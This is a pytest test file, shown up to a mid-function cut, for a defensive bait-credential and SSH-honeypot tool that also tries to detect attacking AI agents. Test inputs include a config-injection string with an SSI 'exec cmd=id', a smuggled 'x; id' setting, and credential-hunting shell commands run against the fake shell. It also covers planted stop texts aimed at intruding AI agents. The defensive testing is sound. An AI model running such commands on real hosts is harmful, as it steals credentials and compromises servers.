# NovaShield - Copyright (C) 2026 GamerNova.net and Crypto90
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Traps: bait, detection in the logs, what the administrator hears, and the fake shell for AI agents."""
import os
import re
import shutil
import socket
import subprocess
import time
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from novashield import engine, honeyshell, notify, realtime, shield, ssh_honeypot, traps
from novashield.db import session_scope
from novashield.models import Host, ThreatEvent, ThreatIP, TrapBait, TrapHit, utcnow
from novashield.remediation import playbooks as pbs
from novashield.settings_store import DEFAULTS, all_settings

SCANNER = Path(shield.__file__).parent / "scanner"
CI = os.environ.get("GITHUB_ACTIONS") == "true"
_net = iter(range(1, 250))


@pytest.fixture()
def sent(monkeypatch):
    out = []

    def fake(event, severity, title, message="", **kw):
        out.append({"event": event, "severity": severity, "title": title, "message": message, **kw})

    for mod in (traps, shield, notify):
        monkeypatch.setattr(mod, "notify", fake)
    return out


@pytest.fixture()
def host():
    with session_scope() as db:
        h = Host(name=f"trap-{time.time_ns()}", address="192.0.2.77", kind="linux", status="online")
        db.add(h)
        db.flush()
        hid = h.id
    yield hid
    with session_scope() as db:
        db.query(TrapHit).filter(TrapHit.host_id == hid).delete()
        db.delete(db.get(Host, hid))


def install(hid, place, output):
    with session_scope() as db:
        h = db.get(Host, hid)
        pb = next(k for k, v in traps.PLAYBOOKS.items() if v == place)
        info = traps.playbook_info(db, h, pb)
        traps.job_done(db, h, pb, {"action": "install"}, "success", output)
        return info, traps.ensure(db, place, h)


def clf(ip, path, status=200, user="-", at=None, ua="curl/8"):
    t = (at or utcnow()).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - {user} [{t}] "GET {path} HTTP/1.1" {status} 900 "-" "{ua}"'


def ingest(hid, ssh=(), web=(), app=(), **settings):
    """The path a scan takes: parse, score, report. Returns the blocked addresses."""
    with session_scope() as db:
        h, s = db.get(Host, hid), {**all_settings(db), "shield_mode": "protect", **settings}
        engine._ingest_logs(db, h, {"meta": {"tz": "+0000"}}, {"ssh_log": list(ssh), "web_log": list(web), "app_log": list(app)}, s)
        return {t.ip for t in shield.evaluate(db, s)}


def ssh_line(user, ip, what="Invalid user {u} from {ip} port 4242"):
    return f"{utcnow():%Y-%m-%dT%H:%M:%S}+0000 srv sshd[99]: " + what.format(u=user, ip=ip)


# --------------------------------------------------------------------------- bait


def test_bait_is_different_everywhere_and_does_not_name_novashield(host):
    with session_scope() as db:
        h = db.get(Host, host)
        w, f, again = traps.ensure(db, "web", h), traps.ensure(db, "files", h), traps.ensure(db, "web", h)
        assert w == again and len({w.username, f.username, w.password, f.password}) == 4
        everything = traps.web_files(w, DEFAULTS) + traps.host_files(f, DEFAULTS)
        for x in everything:
            assert "novashield" not in x["body"].lower() and "novashield" not in x["path"].lower(), x["path"]
        assert all(traps.find(db, x["body"]) for x in everything if x.get("type") != "html" and "REVIEW" not in x["path"] and "/root/.aws" not in x["path"])
        # the last five digits of the second, as the web server fills them in
        assert traps.find(db, f"Invalid user {w.username}45308 from 1.2.3.4", now=1797645400) == (w, 1797645308)
        assert traps.find(db, f"Failed password for invalid user {f.username} from 1.2.3.4") == (f, 0)
        for other in ("deploy_abc", f"x{w.username}", w.username + "x", w.username[:-1], "backup_aaaaaaa", "", f.username + "45308",
                      w.username + "4530"):
            assert traps.find(db, f"user {other} ") is None, other
        # ordinary names: nothing in them is special, so nobody can filter them out
        for b in (w, f):
            assert not traps.BAIT_RE.search(b.username) and re.fullmatch(r"[a-z]+([._][a-z]+)?", b.username), b.username
        # texts for AI agents are for websites and the honeypot, never for files on a real server
        note = traps.notice(w)
        assert all(note in x["body"] for x in traps.web_files(w, DEFAULTS))
        assert not any("agent" in x["body"].lower() or "your task" in x["body"].lower() for x in traps.host_files(f, {**DEFAULTS, "traps_ai_stop_text": "agent stop"}))
        assert not any(note in x["body"] for x in traps.web_files(w, {**DEFAULTS, "traps_ai_notice": False}))


def test_own_texts_cannot_break_out_of_the_web_server_configuration():
    evil = 'a"; return 301 http://x; $host ${host} <!--#exec cmd="id" --> \\ */ \n }'
    out = traps.clean_stop_text(evil)
    assert "$" not in out and "<!--" not in out and "\n" not in out and "*/" not in out
    assert len(traps.clean_stop_text("x" * 5000)) == traps.STOP_TEXT_MAX
    b = traps.Bait(1, "web", 1, "h", "abcdefg", "deploy_abcdefg", "pw", "seed")
    http, _ = traps.nginx_conf({"loc": "x1", "files": traps.web_files(b, {"traps_ai_stop_text": evil})})
    for m in re.finditer(r'^    "/x1/./\w" (".*?(?<!\\)(?:\\\\)*");$', http, re.S | re.M):
        assert "return 301" not in m.group(1) or '\\"' in m.group(1)
    assert '\\"; return 301' in http and http.count("${") == http.count("${ns_trap_ts}")


# --------------------------------------------------------------------------- detection


def test_a_stolen_website_login_blocks_the_thief_and_names_who_fetched_it(host, sent):
    _, bait = install(host, "web", "NS_TRAPS sites=3 served=3 real=0\n")
    thief, buyer, bystander = "198.51.100.23", "203.0.113.45", "198.51.100.99"
    at = utcnow() - timedelta(minutes=5)
    served = int(at.replace(tzinfo=timezone.utc).timestamp())
    blocked = ingest(host, web=[clf(thief, "/.env?x=1", at=at), clf(bystander, "/index.html", at=at), clf(bystander, "/.env", 404, at=at)])
    assert not blocked and not [n for n in sent if n["event"] == "trap"]  # fetching alone is no message
    with session_scope() as db:
        hit = db.query(TrapHit).filter(TrapHit.host_id == host).one()
        assert (hit.kind, hit.ip) == ("fetch", thief)
    user = f"{bait.username}{served % 100000:05d}"
    blocked = ingest(host, ssh=[ssh_line(user, buyer), ssh_line(user, buyer, "Failed password for invalid user {u} from {ip} port 4242 ssh2"), ssh_line("admin", bystander)],
                     shield_threshold=500.0)
    assert blocked == {buyer}  # one attempt is enough, whatever the threshold
    msgs = [n for n in sent if n["event"] == "trap"]
    assert msgs and all(n["severity"] == "high" and n["dedup_key"] == msgs[0]["dedup_key"] for n in msgs)
    assert buyer in msgs[0]["title"] and thief in msgs[0]["message"] and "another address" in msgs[0]["message"]
    with session_scope() as db:
        use = db.query(TrapHit).filter(TrapHit.host_id == host, TrapHit.kind == "use").one()
        assert use.count == 2 and use.level == "high"


def test_a_login_from_a_server_file_means_the_server_is_compromised(host, sent):
    _, bait = install(host, "files", "NS_TRAPS files=5 skipped=0 alarm=1\n")
    ingest(host, web=[clf("198.51.100.31", "/admin/", 401, user=bait.username)])
    n = next(n for n in sent if n["event"] == "trap")
    assert n["severity"] == "critical" and "probably compromised" in n["title"]
    assert n["actions"][0]["action"] == "isolate_host" and n["actions"][0]["params"]["host_id"] == host
    sent.clear()
    # from a protected address (here: the LAN) nothing is blocked, but the message comes
    assert ingest(host, ssh=[ssh_line(bait.username, "192.168.7.7")]) == set()
    n = next(n for n in sent if n["event"] == "trap")
    assert "never blocked" in n["message"] and [a["action"] for a in n["actions"]] == ["isolate_host"]


def test_other_sites_cannot_get_visitors_blocked(host, sent):
    """An <img> on a foreign page can request any path with the visitor's address: that must not be worth a block."""
    _, bait = install(host, "web", "NS_TRAPS sites=1 served=1 real=0\n")
    visitor = "198.51.100.71"
    assert ingest(host, web=[clf(visitor, "/.env"), clf(visitor, f"/?u={bait.username}_1797645308"), clf(visitor, f"/{bait.username}.png")]) == set()
    assert not [n for n in sent if n["event"] == "trap"]
    assert shield.WEIGHTS["trap_fetch"] <= shield.WEIGHTS["web_exploit"]


def test_bait_in_service_logins_and_after_the_server_is_gone(host, sent):
    _, bait = install(host, "files", "")
    line = f"{utcnow():%b %d %H:%M:%S} srv dovecot[1]: imap-login: Disconnected (auth failed, 1 attempts): user=<{bait.username}>, method=PLAIN, rip=198.51.100.40, lip=192.0.2.1"
    ingest(host, app=[line])
    assert any(n["event"] == "trap" for n in sent)
    with session_scope() as db:
        gone = Host(name=f"gone-{time.time_ns()}", address="192.0.2.78", kind="linux")
        db.add(gone)
        db.flush()
        old, name = traps.ensure(db, "files", gone), gone.name
        db.delete(gone)
    sent.clear()
    ingest(host, ssh=[ssh_line(old.username, "198.51.100.41")])
    assert name in next(n for n in sent if n["event"] == "trap")["title"]


def test_crawlers_that_ignore_robots_txt(host, sent):
    _, bait = install(host, "web", "NS_TRAPS sites=1 served=1 real=0\n")
    path = traps.names(bait)["crawl"]
    snip = traps.crawl_snippet(bait)
    assert f"Disallow: {path}/" in snip["robots"] and f'href="{path}/"' in snip["link"]
    ip = "198.51.100.52"
    assert ingest(host, web=[clf(ip, path + "/")]) == set()
    assert ip in ingest(host, web=[clf(ip, f"{path}/{i}/", at=utcnow() + timedelta(seconds=2 + i)) for i in range(3)])
    # the distributed-scraper detector counts it for the signature
    from novashield import botnet

    g = botnet._Group()
    for i in range(3):
        g.add(f"198.51.100.{i}", "UA", "", path, 200, True)
    assert g.trap == 3


def test_live_stream_finds_the_same_and_reports_opened_files(host, sent, monkeypatch):
    monkeypatch.setattr(realtime, "broadcast_block", lambda ips: None)
    _, web = install(host, "web", "NS_TRAPS sites=1 served=1 real=0\n")
    _, bait = install(host, "files", "NS_TRAPS files=5 skipped=0 alarm=1\n")
    with session_scope() as db:
        h = db.get(Host, host)
        opts = dict(h.options)
        opts["traps"] = {**opts["traps"], "files": {**opts["traps"]["files"], "at": "2020-01-01T00:00:00Z"}}
        h.options = opts
        path = opts["traps"]["files"]["paths"][0]
    now = int(time.time())
    w = realtime.Watcher(host)
    w._process([f"T {now} direct {path}", f"T {now} bulk {path}", f"T {now} direct /etc/passwd", "T x", "T 5 direct",
                "W " + clf("198.51.100.61", "/backup.sql"), "S " + ssh_line(web.username + f"{now % 100000:05d}", "198.51.100.62")])
    got = [n for n in sent if n["event"] == "trap"]
    assert [n["severity"] for n in got] == ["high", "high"] and path in got[0]["message"] and "198.51.100.62" in got[1]["title"]
    with session_scope() as db:
        kinds = sorted((x.kind, x.level) for x in db.query(TrapHit).filter(TrapHit.host_id == host))
    assert kinds == [("fetch", "low"), ("read", "high"), ("read", "low"), ("use", "high")]


def test_own_checks_are_no_hits_and_the_website_scan_knows_the_fakes(host, sent):
    info, bait = install(host, "web", "NS_TRAPS sites=2 served=1 real=1\n")
    assert "REAL" in next(n for n in sent if n["event"] == "trap")["message"]  # a real secret file was public before
    ingest(host, web=[clf("127.0.0.1", "/.env", ua=traps.CHECK_UA)])
    with session_scope() as db:
        assert db.query(TrapHit).filter(TrapHit.host_id == host).count() == 0
    body = info["files"][0]["body"]
    assert traps.is_bait_body(body.replace(traps.TS, "45308").encode()) and not traps.is_bait_body(b"DB_PASSWORD=real\nDB_USER=deploy_abcdefg\n")
    with session_scope() as db:
        h = db.get(Host, host)
        traps.job_done(db, h, "traps_web", {"action": "remove"}, "failed", "")
        assert "web" in traps.state(h)
        traps.job_done(db, h, "traps_web", {"action": "remove"}, "success", "")
        assert "web" not in traps.state(h)


def test_access_log_user_field_keeps_the_rest_in_place():
    ev, info = shield.parse_web_line(clf("198.51.100.1", "/x?y", 404, user="bob", ua="Mozilla/5.0 x"), utcnow())
    assert (info["user"], info["path"], info["status"], info["ua"], info["ref"]) == ("bob", "/x?y", 404, "Mozilla/5.0 x", "")
    t = time.monotonic()
    shield.parse_web_line("a " * 20000, utcnow())
    assert time.monotonic() - t < 1


# --------------------------------------------------------------------------- honeypot


def shell(terminal=True, **settings):
    clock = [100.0]
    b = traps.Bait(1, "honeypot", None, "", "abcdefg", "ops_abcdefg", "pw123", "seed")
    v = honeyshell.Visitor(0)
    sh = honeyshell.Shell(b, v, {**DEFAULTS, **settings}, "srv", ssh_honeypot.answer, terminal, clock=lambda: clock[0])
    return sh, v, clock


def test_fake_shell_tells_ai_agents_from_scripts():
    sh, v, clock = shell()
    assert v.question in honeyshell.policy(v, clock[0]) and not v.verdict
    assert "wrong answer" in sh.run("session-verify 4711")[0] and not v.verdict
    clock[0] += 3
    assert "verified" in sh.run(f"session-verify {v.answer}")[0] and v.verdict == "ai"
    out, _, _ = sh.run('session-register --agent "Model X" --operator=unknown --goal find database passwords --tools ssh, nmap')
    assert v.said["agent"] == "Model X" and v.said["goal"] == "find database passwords" and v.said["operator"] == "unknown"
    assert traps.notice(sh.bait) in out
    sh, v, clock = shell()
    honeyshell.policy(v, clock[0])
    clock[0] += 25
    sh.run(f"session-verify {v.answer}")
    assert v.verdict == "maybe_ai"  # a person at a terminal could do that
    import random

    for seed in range(40):
        q, a = honeyshell.question(random.Random(seed))
        assert q and re.fullmatch(r"[a-z0-9]+", a)


def test_fake_shell_has_bait_and_no_end():
    sh, v, _ = shell()
    assert "handover.txt" in sh.run("ls")[0] and sh.bait.password in sh.run("cat handover.txt")[0]
    assert "/.env" in sh.run("find / -name '*.env'")[0]
    assert sh.bait.username in sh.run("grep -rn password /root /opt 2>/dev/null | head -5")[0] or "password" in sh.run("grep -ri password /root")[0].lower()
    assert sh.run("cat /nope")[0].endswith("No such file or directory")
    assert sh.run("cat /proc/cpuinfo | grep name | wc -l")[0] == "4" and sh.run("whoami; id")[0].startswith("root\nuid=0")
    path = sh.archive
    for depth in range(1, 80):  # the key is always one level deeper
        path += "/" + next(x for x in sh.run(f"ls {path}")[0].split("\n") if x.startswith("vol-"))
        text, wait, _ = sh.run(f"decrypt {path}/part-01.enc")
        assert "missing" in text and wait >= 8
        assert f"{path}/vol-" in sh.run(f"cat {path}/INDEX")[0]
    assert v.deepest >= 79
    assert len(sh.run(f"find {sh.archive}")[0]) <= honeyshell.OUT_MAX
    assert sh.run("cd ../../../..; pwd")[0] == "/" and sh.run("exit")[2]
    for junk in ("", ";;;", "'", "cat " + "../" * 3000, "a|b|c|d", "\x00", "ls " + "x" * 9000, "grep", "session-register", "vault-unlock", "decrypt"):
        sh.run(junk)


def test_the_vault_cannot_be_opened():
    sh, v, clock = shell()
    code, opened = ["0"] * 24, False
    for pos in range(24):  # the best strategy needs more tries than one code lives
        for d in "0123456789":
            code[pos] = d
            out = sh.run("vault-unlock " + "".join(code))[0]
            opened |= "correct" in out
            m = re.match(r"(\d+) of 24", out)
            if m and v.vault_code and v.vault_code[pos] == d:
                break
    assert not opened and v.said["vault_tries"] > honeyshell.VAULT_TRIES


def test_bait_login_opens_the_honeypot_and_blocks_later(sent, monkeypatch):
    monkeypatch.setattr(ssh_honeypot, "AI_GRACE_S", 0.2)
    import asyncio

    import asyncssh

    with session_scope() as db:
        b = traps.ensure(db, "honeypot")
        db.query(ThreatIP).filter(ThreatIP.ip == "127.0.0.1").delete()

    async def scenario():
        st = await ssh_honeypot.reconfigure(28023, shell=True, ai=True)
        assert st["listening"] and st["ai"], st
        try:
            kw = dict(port=28023, known_hosts=None, client_keys=None, config=None)
            with pytest.raises(asyncssh.PermissionDenied):
                await asyncssh.connect("127.0.0.1", username=b.username, password="wrong-one", preferred_auth="password", **kw)
            async with asyncssh.connect("127.0.0.1", username=b.username, password=b.password, **kw) as c:
                r = await c.run("cat /root/handover.txt")  # agents run one command per connection
                assert b.password in r.stdout and "session-verify" in r.stderr
                v = honeyshell.visitor("127.0.0.1")
                r = await c.run(f"session-verify {v.answer} && session-register --agent TestBot --goal 'read the mail'")
                assert "registered" in r.stdout and "Session policy" not in r.stderr
        finally:
            await asyncio.sleep(0.4)
            await ssh_honeypot.reconfigure(0)

    asyncio.run(scenario())
    titles = [n["title"] for n in sent]
    assert any("used a login from the SSH honeypot" in t for t in titles) and any("AI agent is attacking" in t for t in titles)
    with session_scope() as db:
        from novashield.models import HoneypotSession

        s = db.query(HoneypotSession).filter(HoneypotSession.verdict == "ai").order_by(HoneypotSession.id.desc()).first()
        assert s.answers["agent"] == "TestBot"
        assert db.query(ThreatIP).filter(ThreatIP.ip == "127.0.0.1").one().kinds["ssh_honeypot"] >= 1  # scored after the grace time
        db.query(ThreatEvent).filter(ThreatEvent.ip == "127.0.0.1", ThreatEvent.kind == "ssh_honeypot").delete()


# --------------------------------------------------------------------------- API


def test_api_switches_and_settings(host, monkeypatch):
    from fastapi import HTTPException

    from novashield.api import trap_routes
    from novashield.remediation import runner

    started = []
    monkeypatch.setattr(runner, "start_job", lambda *a: started.append(a) or 7)

    class P:
        username, ip = "admin", "192.0.2.1"

    import asyncio

    with session_scope() as db:
        assert asyncio.run(trap_routes.switch(host, trap_routes.SwitchIn(place="web", on=True), P(), db)) == {"job": 7}
        asyncio.run(trap_routes.switch(host, trap_routes.SwitchIn(place="files", on=False), P(), db))
        assert [(a[1], a[2]["action"]) for a in started] == [("traps_web", "install"), ("traps_files", "remove")]
    install(host, "web", "NS_TRAPS sites=2 served=2 real=0\n")
    with session_scope() as db:
        db.get(Host, host).facts = {"websites": ["shop.example.com"], "web_servers": ["nginx|nginx version: nginx/1.24.0"]}  # as a scan stores them
    with session_scope() as db:
        d = trap_routes.overview(P(), db)
        row = next(h for h in d["hosts"] if h["id"] == host)
        assert row["web"]["served"] == 2 and row["web_server"] and "Disallow" in row["crawl"]["robots"] and row["files"] is None
    ok = {"traps_ssh_target": " honey.example.org:2222 ", "traps_aws_key_id": "AKIAABC", "traps_ai_stop_text": "a $b\nc"}
    trap_routes.clean_settings(ok)
    assert ok == {"traps_ssh_target": "honey.example.org:2222", "traps_aws_key_id": "AKIAABC", "traps_ai_stop_text": "a b c"}
    for bad in ({"traps_ssh_target": "a b"}, {"traps_ssh_target": "x:99999"}, {"traps_ssh_target": "x; id"}, {"traps_aws_key_id": "ak'"}, {"traps_aws_secret": "a b"}):
        with pytest.raises(HTTPException):
            trap_routes.clean_settings(bad)


# --------------------------------------------------------------------------- the real web servers and scripts


def _info(place, hid):
    with session_scope() as db:
        return traps.playbook_info(db, db.get(Host, hid), next(k for k, v in traps.PLAYBOOKS.items() if v == place))


def _free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _get(port, path):
    try:
        with urllib.request.urlopen(f"http://127.0.0.1:{port}{path}", timeout=5) as r:
            return r.status, r.headers.get("Content-Type", ""), r.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, "", ""


def _check_site(port, info):
    for _ in range(50):
        try:
            if _get(port, "/")[2] == "hello":
                break
        except OSError:
            time.sleep(0.1)
    before = int(time.time())
    for f in info["files"]:
        status, ctype, body = _get(port, f["path"])
        assert status == 200 and ctype.startswith("text/html" if f["type"] == "html" else "text/plain"), (f["path"], status, ctype)
        want = f["body"]
        user = re.search(r"DB_USERNAME=(\S+)", info["files"][0]["body"]).group(1).replace(traps.TS, "")
        stamps = {int(x) for x in re.findall(rf"{re.escape(user)}(\d{{5}})", body)}
        if traps.TS in want:  # the last five digits of the second it was served
            now = int(time.time())
            assert len(stamps) == 1 and stamps.pop() in {s % 100000 for s in range(before - 1, now + 2)}, (f["path"], body[:300])
        assert re.sub(rf"({re.escape(user)})\d{{5}}", rf"\1{traps.TS}", body) == want, f["path"]
    crawl = info["files"][-1]["path"]
    assert _get(port, crawl + "/a/b/")[0] == 200
    assert _get(port, "/")[2] == "hello" and _get(port, "/.envx")[0] == 404 and _get(port, f"/{info['loc']}/t/a")[0] == 404
    assert _get(port, "/blocked")[0] in (403, 404)


def test_real_nginx_serves_the_traps(host, tmp_path):
    nginx = shutil.which("nginx") or (os.path.exists("/usr/sbin/nginx") and "/usr/sbin/nginx")
    if not nginx:
        pytest.skip("no nginx")
    info = _info("web", host)
    http, server = traps.nginx_conf(info)
    port = _free_port()
    (tmp_path / "www").mkdir()
    (tmp_path / "www" / "index.html").write_text("hello")
    (tmp_path / "traps-http.conf").write_text(http)
    (tmp_path / "traps-server.conf").write_text(server)
    tmpdirs = "".join(f"{x}_temp_path {tmp_path}/{x};" for x in ("client_body", "proxy", "fastcgi", "uwsgi", "scgi"))
    (tmp_path / "n.conf").write_text(f"""pid {tmp_path}/n.pid; error_log {tmp_path}/err.log; daemon off; master_process off;
events {{}}
http {{ {tmpdirs} access_log {tmp_path}/access.log; include {tmp_path}/traps-http.conf;
  map $uri $ns_bad_path {{ default 0; "~*/\\.env" 1; }}
  server {{ listen 127.0.0.1:{port}; server_name a.example;
    include {tmp_path}/traps-server.conf;
    if ($ns_bad_path) {{ return 403; }}
    location / {{ root {tmp_path}/www; }} location = /blocked {{ return 403; }} location ~ /\\. {{ deny all; return 404; }} }} }}""")
    p = subprocess.Popen([nginx, "-c", str(tmp_path / "n.conf"), "-e", str(tmp_path / "err.log")], start_new_session=True)
    try:
        # /.envx is refused by the simulated web protection, not answered by a trap
        for _ in range(50):
            try:
                _get(port, "/")
                break
            except OSError:
                time.sleep(0.1)
        assert _get(port, "/.envx")[0] == 403
        (tmp_path / "n.conf").write_text((tmp_path / "n.conf").read_text().replace('"~*/\\.env" 1;', '"~*/\\.env$" 1;'))
        p.terminate()
        p.wait(10)
        p = subprocess.Popen([nginx, "-c", str(tmp_path / "n.conf"), "-e", str(tmp_path / "err.log")], start_new_session=True)
        _check_site(port, info)
        line = next(x for x in (tmp_path / "access.log").read_text().splitlines() if "/backup.sql" in x)
        assert shield.parse_web_line(line, utcnow())[1]["path"] == "/backup.sql"  # the log shows what was asked for
    finally:
        p.terminate()
        p.wait(10)


def _apache_modules():
    for d in ("/usr/lib/apache2/modules", "/usr/libexec/apache2", "/usr/lib64/httpd/modules"):
        if os.path.isdir(d):
            return d
    return None


def test_real_apache_serves_the_traps(host, tmp_path):
    httpd = next((x for x in ("/usr/sbin/apache2", "/usr/sbin/httpd") if os.path.exists(x)), None)
    mods = _apache_modules()
    if not httpd or not mods:
        pytest.skip("no Apache")
    info = _info("web", host)
    web = tmp_path / "traps"
    web.mkdir()
    conf, files = traps.apache_conf(info, str(web))
    for name, body in files.items():
        (web / name).write_text(body)
    (tmp_path / "www").mkdir()
    (tmp_path / "www" / "index.html").write_text("hello")
    port = _free_port()
    load = "\n".join(f"LoadModule {m}_module {mods}/mod_{m}.so" for m in
                     ("mpm_prefork" if os.path.exists(f"{mods}/mod_mpm_prefork.so") else "mpm_event", "authz_core", "authz_host", "dir", "mime", "alias", "include", "setenvif", "log_config",
                      "rewrite", "unixd") if os.path.exists(f"{mods}/mod_{m}.so"))
    types = next((x for x in ("/etc/mime.types", "/etc/apache2/mime.types") if os.path.exists(x)), "/dev/null")
    (tmp_path / "h.conf").write_text(f"""ServerRoot {tmp_path}
ServerName localhost
Listen 127.0.0.1:{port}
PidFile {tmp_path}/h.pid
ErrorLog {tmp_path}/err.log
Mutex file:{tmp_path}
{load}
TypesConfig {types}
DocumentRoot {tmp_path}/www
<Directory />
  Require all denied
</Directory>
SetEnvIfNoCase Request_URI "/\\.env" ns_block
SetEnvIfNoCase Request_URI "^/blocked" ns_block
<Location "/">
  AuthMerging And
  <RequireAll>
    Require all granted
    Require not env ns_block
  </RequireAll>
</Location>
{conf}
<VirtualHost 127.0.0.1:{port}>
  ServerName a.example
  DocumentRoot {tmp_path}/www
  <Directory {tmp_path}/www>
    Require all granted
  </Directory>
</VirtualHost>
""")
    t = subprocess.run([httpd, "-t", "-f", str(tmp_path / "h.conf")], capture_output=True, text=True)
    assert t.returncode == 0, t.stderr
    p = subprocess.Popen([httpd, "-D", "FOREGROUND", "-f", str(tmp_path / "h.conf")], stderr=subprocess.DEVNULL, start_new_session=True)
    try:
        for _ in range(50):
            try:
                _get(port, "/")
                break
            except OSError:
                time.sleep(0.1)
        assert _get(port, "/.envx")[0] == 403  # the web protection keeps working for everything else
        conf_text = (tmp_path / "h.conf").read_text()
        (tmp_path / "h.conf").write_text(conf_text.replace('Request_URI "/\\.env" ns_block', 'Request_URI "/\\.env$" ns_block'))
        p.terminate()
        p.wait(15)
        p = subprocess.Popen([httpd, "-D", "FOREGROUND", "-f", str(tmp_path / "h.conf")], stderr=subprocess.DEVNULL, start_new_session=True)
        _check_site(port, info)
    finally:
        p.terminate()
        p.wait(15)


def _sh():
    return "/bin/dash" if os.path.exists("/bin/dash") else "sh"


def _gnu_stat():
    return subprocess.run(["stat", "-c", "%X", "/"], capture_output=True).returncode == 0


def _relocate(script, root):
    """The same script with its absolute paths below a test directory."""
    for d in ("/opt", "/root", "/var/backups", "/var/lib/novashield-traps"):
        script = script.replace(d, f"{root}{d}")
    return script


def test_files_are_placed_watched_and_removed(host, tmp_path):
    if not _gnu_stat():
        pytest.skip("needs GNU or busybox stat")
    info = _info("files", host)
    info = {**info, "files": [{**f, "path": f"{tmp_path}{f['path']}"} for f in info["files"]]}
    for d in ("opt", "root", "var/backups", "var/lib"):
        (tmp_path / d).mkdir(parents=True)
    mine = Path(info["files"][3]["path"])
    mine.write_text("the administrator's own file")
    (tmp_path / "root" / ".aws").mkdir()

    def run(action):
        s = pbs.render(pbs.get("traps_files"), {"traps": info}, {"action": action}, "t1").replace("/var/backups/novashield", f"{tmp_path}/nsb")
        s = s.replace("/var/lib/novashield-traps", f"{tmp_path}/var/lib/novashield-traps")
        r = subprocess.run([_sh()], input=s, text=True, capture_output=True, timeout=60)
        assert r.returncode == 0, r.stdout + r.stderr
        return r.stdout

    out = run("install")
    assert re.search(r"NS_TRAPS files=3 skipped=2 alarm=[01]", out), out  # the own file and the ~/.aws in use stay
    assert mine.read_text() == "the administrator's own file" and not list((tmp_path / "root" / ".aws").iterdir())
    env, dump = Path(info["files"][0]["path"]), Path(info["files"][2]["path"])
    assert env.read_text() == info["files"][0]["body"] and oct(env.stat().st_mode)[-3:] == "644"
    os.utime(env, (946684800, env.stat().st_mtime))  # this check was a read too: arm the alarm again
    if "alarm=1" in out:
        _check_watch(tmp_path, env, dump, env.parent / info["dull"])
    elif CI:
        pytest.fail("the CI disk should record access times: " + out)
    assert "files=3" in run("install")  # again: the same result
    dump.write_text("changed")
    out = run("remove")
    assert "left alone, it was changed" in out and dump.exists() and not env.exists() and not env.parent.exists() and mine.exists()
    assert not (tmp_path / "var/lib/novashield-traps").exists()


def _check_watch(root, env, dump, dull):
    """The trap part of the log stream: direct reads and reads of everything."""
    src = (SCANNER / "watch.sh").read_text()
    part = src[src.index("traps() {"):src.index("traps &")] + "traps\n"
    p = subprocess.Popen([_sh(), "-c", part], stdout=subprocess.PIPE, text=True,
                         env={**os.environ, "NS_TRAPS_DIR": f"{root}/var/lib/novashield-traps", "NS_TRAPS_EVERY": "0.2", "NS_TRAPS_SETTLE": "1"})
    try:
        import threading

        lines = []
        threading.Thread(target=lambda: lines.extend(iter(p.stdout.readline, "")), daemon=True).start()

        def wait(n):
            end = time.time() + 10
            while len(lines) < n and time.time() < end:
                time.sleep(0.05)
            return [x.split(" ", 3)[2:] for x in lines]

        time.sleep(0.6)
        assert lines == []  # nothing was read yet
        env.read_text()
        assert wait(1) == [["direct", f"{env}\n"]]
        for f in (dull, env):
            f.read_text()
        assert wait(2)[1] == ["bulk", f"{env}\n"]
        dump.read_text()
        assert wait(3)[2] == ["direct", f"{dump}\n"]
        time.sleep(1.5)
        assert len(lines) == 3  # each read once
    finally:
        p.kill()


def _root(script, **env):
    return subprocess.run(["sudo", "-n", "env", *[f"{k}={v}" for k, v in env.items()], "sh"], input=script, text=True, capture_output=True, timeout=120)


@pytest.mark.parametrize("server", ["nginx", "apache"])
def test_playbook_on_a_real_system(host, server):
    """The whole playbook against the distribution's own web server. Changes /etc, so only on a throw-away CI machine."""
    if not CI or not shutil.which("sudo"):
        pytest.skip("only on CI runners")
    if not os.path.exists("/usr/sbin/nginx" if server == "nginx" else "/usr/sbin/apache2"):
        pytest.skip(f"no {server}")
    svc, other = ("nginx", "apache2") if server == "nginx" else ("apache2", "nginx")
    site = {"nginx": ("/etc/nginx/conf.d/shop.conf", "server {\n    listen 80;\n    server_name shop.example.test;\n    location / { return 200 hello; }\n}\n"),
            "apache": ("/etc/apache2/sites-enabled/shop.conf",
                       "<VirtualHost *:80>\n  ServerName shop.example.test\n  DocumentRoot /var/www/html\n</VirtualHost>\n")}[server]
    _root(f"systemctl stop {other}; cat > {site[0]} <<'X'\n{site[1]}X\nsystemctl restart {svc}")
    info = _info("web", host)

    def play(pid, inf, params):
        s = pbs.render(pbs.get(pid), inf, {"server": "auto" if pid == "traps_web" else "", **params}, "t1")
        return _root(s)

    def fetch(path):
        return subprocess.run(["curl", "-s", "-m", "5", "--resolve", "shop.example.test:80:127.0.0.1", f"http://shop.example.test{path}"],
                              capture_output=True, text=True).stdout

    try:
        play("nginx_protection" if server == "nginx" else "apache_protection", {}, {})  # closes /.env - the trap has to come first
        r = play("traps_web", {"traps": info}, {"action": "install", "server": server})
        m = re.search(r"NS_TRAPS sites=(\d+) served=(\d+) real=0", r.stdout)
        assert r.returncode == 0 and m and int(m.group(1)) >= 1 and m.group(1) == m.group(2), r.stdout + r.stderr  # the runner's own name counts too
        assert re.search(info["mark"], fetch("/.env")) and re.search(info["mark"], fetch("/backup.sql"))
        assert play("traps_web", {"traps": info}, {"action": "install"}).returncode == 0
        conf = _root(f"cat {site[0]}").stdout
        assert conf.count("novashield-traps") == (1 if server == "nginx" else 0)
        r = play("traps_web", {"traps": info}, {"action": "remove"})
        assert r.returncode == 0, r.stdout + r.stderr
        assert not re.search(info["mark"], fetch("/.env")), "the trap still answers after the removal"
        assert "novashield-traps" not in _root("grep -rs novashield-traps /etc/nginx /etc/apache2").stdout
        assert fetch("/") != ""
    finally:
        _root(f"rm -f {site[0]}; systemctl restart {svc}")


def test_settings_are_saved_checked_and_reach_the_honeypot(monkeypatch):
    import asyncio
    from types import SimpleNamespace

    from fastapi import HTTPException

    from novashield.api import system_routes

    calls = []

    async def reconfigure(*a):
        calls.append(a)

    monkeypatch.setattr(system_routes.ssh_honeypot, "reconfigure", reconfigure)
    p, req = SimpleNamespace(username="admin", ip="192.0.2.1"), SimpleNamespace(headers={}, client=None)

    def put(**values):
        with session_scope() as db:
            return asyncio.run(system_routes.put_settings(values, req, p, db))["values"]

    try:
        out = put(traps_ssh_target="honey.example.org:2222", traps_ai_stop_text="stop $now", honeypot_ssh_ai=False)
